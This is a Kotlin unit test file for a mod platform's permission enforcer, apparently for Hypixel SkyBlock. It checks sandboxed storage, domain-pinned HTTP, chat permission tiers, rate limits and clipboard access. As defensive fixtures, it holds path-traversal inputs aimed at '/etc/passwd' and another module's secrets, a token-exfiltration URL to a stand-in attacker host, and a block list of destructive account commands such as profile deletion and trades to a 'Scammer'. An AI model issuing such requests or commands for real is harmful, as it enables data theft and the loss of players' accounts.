package dev.skyblock.platform.runtime

import dev.skyblock.platform.registry.ClipboardPermission
import dev.skyblock.platform.registry.PermissionManifest
import dev.skyblock.platform.sdk.CapabilityDeniedException
import dev.skyblock.platform.sdk.ChatSendStatus
import dev.skyblock.platform.sdk.DestructiveCommandBlockedException
import dev.skyblock.platform.sdk.HttpRequest
import dev.skyblock.platform.sdk.HttpResponse
import org.junit.jupiter.api.Assertions.assertEquals
import org.junit.jupiter.api.Assertions.assertNull
import org.junit.jupiter.api.Assertions.assertThrows
import org.junit.jupiter.api.Assertions.assertTrue
import org.junit.jupiter.api.Test
import org.junit.jupiter.api.io.TempDir
import java.nio.file.Path

class PermissionEnforcerTest {

    @Test
    fun `scoped storage isolates files and blocks path traversal`(@TempDir tempDir: Path) {
        val storage = ScopedStorageImpl(moduleId = "acme-dungeons", rootDir = tempDir.resolve("acme-dungeons"))
        storage.writeText("routes/m7.json", """{"rooms": 36}""")
        assertEquals("""{"rooms": 36}""", storage.readText("routes/m7.json"))
        assertTrue(storage.exists("routes/m7.json"))
        assertEquals(listOf("m7.json"), storage.listFiles("routes"))

        assertThrows(SecurityException::class.java) {
            storage.readText("../other-module/secrets.json")
        }
        assertThrows(SecurityException::class.java) {
            storage.writeText("/etc/passwd", "nope")
        }
    }

    @Test
    fun `domain pinned http allows declared hosts and rejects undeclared hosts`() {
        val calls = mutableListOf<String>()
        val transport = HttpTransport { req ->
            calls.add(req.url)
            HttpResponse(200, """{"success":true}""")
        }
        val perms = PermissionManifest(httpDomains = listOf("api.hypixel.net"))
        val http = DomainPinnedHttpClient("acme-dungeons", perms, transport)

        val ok = http.get("https://api.hypixel.net/v2/skyblock/bazaar")
        assertEquals(200, ok.statusCode)
        assertEquals(1, calls.size)

        assertThrows(CapabilityDeniedException::class.java) {
            http.get("https://evil.attacker.com/exfil?token=123")
        }
        assertThrows(CapabilityDeniedException::class.java) {
            http.get("https://api.hypixel.net.evil.com/spoof")
        }
        assertEquals(1, calls.size)
    }

    @Test
    fun `tiered chat enforces subpermissions, rate limits, safe allowlist, and hard blocks destructive commands`() {
        val sentLocal = mutableListOf<String>()
        val sentServer = mutableListOf<String>()
        var fakeClock = 1_000L

        val safePerms = PermissionManifest(chat = setOf("chat.send.party", "chat.send.safe_commands"))
        val chat = TieredChatGateway(
            moduleId = "acme-dungeons",
            permissions = safePerms,
            localSink = { sentLocal.add(it) },
            outgoingSink = { sentServer.add(it) },
            clockMs = { fakeClock },
        )

        // Local display requires zero permissions
        chat.displayLocalMessage("Local debug ping")
        assertEquals(listOf("Local debug ping"), sentLocal)

        // Party chat allowed, guild denied
        assertEquals(ChatSendStatus.SENT, chat.sendPartyMessage("300 Score!").status)
        assertEquals(listOf("/pc 300 Score!"), sentServer)
        assertThrows(CapabilityDeniedException::class.java) {
            chat.sendGuildMessage("unauthorized guild msg")
        }

        // Safe command allowlist
        assertEquals(ChatSendStatus.SENT, chat.sendSafeCommand("/warp dungeon_hub").status)
        assertEquals(ChatSendStatus.SENT, chat.sendSafeCommand("/joininstance master_catacombs_floor_seven").status)
        assertThrows(CapabilityDeniedException::class.java) {
            chat.sendSafeCommand("/msg friend hello")
        }

        // Destructive commands ALWAYS hard-blocked even with high_risk permission
        val highRiskChat = TieredChatGateway(
            moduleId = "risky-mod",
            permissions = PermissionManifest(chat = setOf("chat.send.high_risk", "chat.send.safe_commands")),
            localSink = { sentLocal.add(it) },
            outgoingSink = { sentServer.add(it) },
            clockMs = { fakeClock },
        )

        val destructiveCommands = listOf(
            "/coopadd Scammer",
            "/COOPKICK Teammate",
            "/trade Scammer",
            "/salvage",
            "/deleteprofile",
            "/g disband",
            "/p transfer Scammer",
        )
        for (cmd in destructiveCommands) {
            assertThrows(DestructiveCommandBlockedException::class.java, {
                highRiskChat.sendHighRiskCommandOrChat(cmd)
            }, "Command '$cmd' must be permanently hard-blocked")
        }

        // Rate limiting triggers after burst
        val burstChat = TieredChatGateway(
            moduleId = "spam-mod",
            permissions = PermissionManifest(chat = setOf("chat.send.party")),
            localSink = {},
            outgoingSink = {},
            clockMs = { fakeClock },
            safeBurstLimit = 2,
            windowMs = 10_000L,
        )
        assertEquals(ChatSendStatus.SENT, burstChat.sendPartyMessage("one").status)
        assertEquals(ChatSendStatus.SENT, burstChat.sendPartyMessage("two").status)
        assertEquals(ChatSendStatus.RATE_LIMITED, burstChat.sendPartyMessage("three").status)

        fakeClock += 11_000L
        assertEquals(ChatSendStatus.SENT, burstChat.sendPartyMessage("four").status)
    }

    @Test
    fun `split clipboard enforces read and write separately`() {
        var backingClipboard = "secret-api-key"
        val writeOnly = ScopedClipboardImpl(
            moduleId = "acme-dungeons",
            permissions = PermissionManifest(clipboard = setOf(ClipboardPermission.WRITE)),
            reader = { backingClipboard },
            writer = { backingClipboard = it },
        )

        writeOnly.writeText("copied-dungeon-coords")
        assertEquals("copied-dungeon-coords", backingClipboard)
        assertThrows(CapabilityDeniedException::class.java) {
            writeOnly.readText()
        }

        val readOnly = ScopedClipboardImpl(
            moduleId = "reader-mod",
            permissions = PermissionManifest(clipboard = setOf(ClipboardPermission.READ)),
            reader = { backingClipboard },
            writer = { backingClipboard = it },
        )
        assertEquals("copied-dungeon-coords", readOnly.readText())
        assertThrows(CapabilityDeniedException::class.java) {
            readOnly.writeText("denied")
        }

        val none = ScopedClipboardImpl(
            moduleId = "none-mod",
            permissions = PermissionManifest(),
            reader = { null },
            writer = {},
        )
        assertThrows(CapabilityDeniedException::class.java) { none.readText() }
        assertThrows(CapabilityDeniedException::class.java) { none.writeText("x") }
    }
}
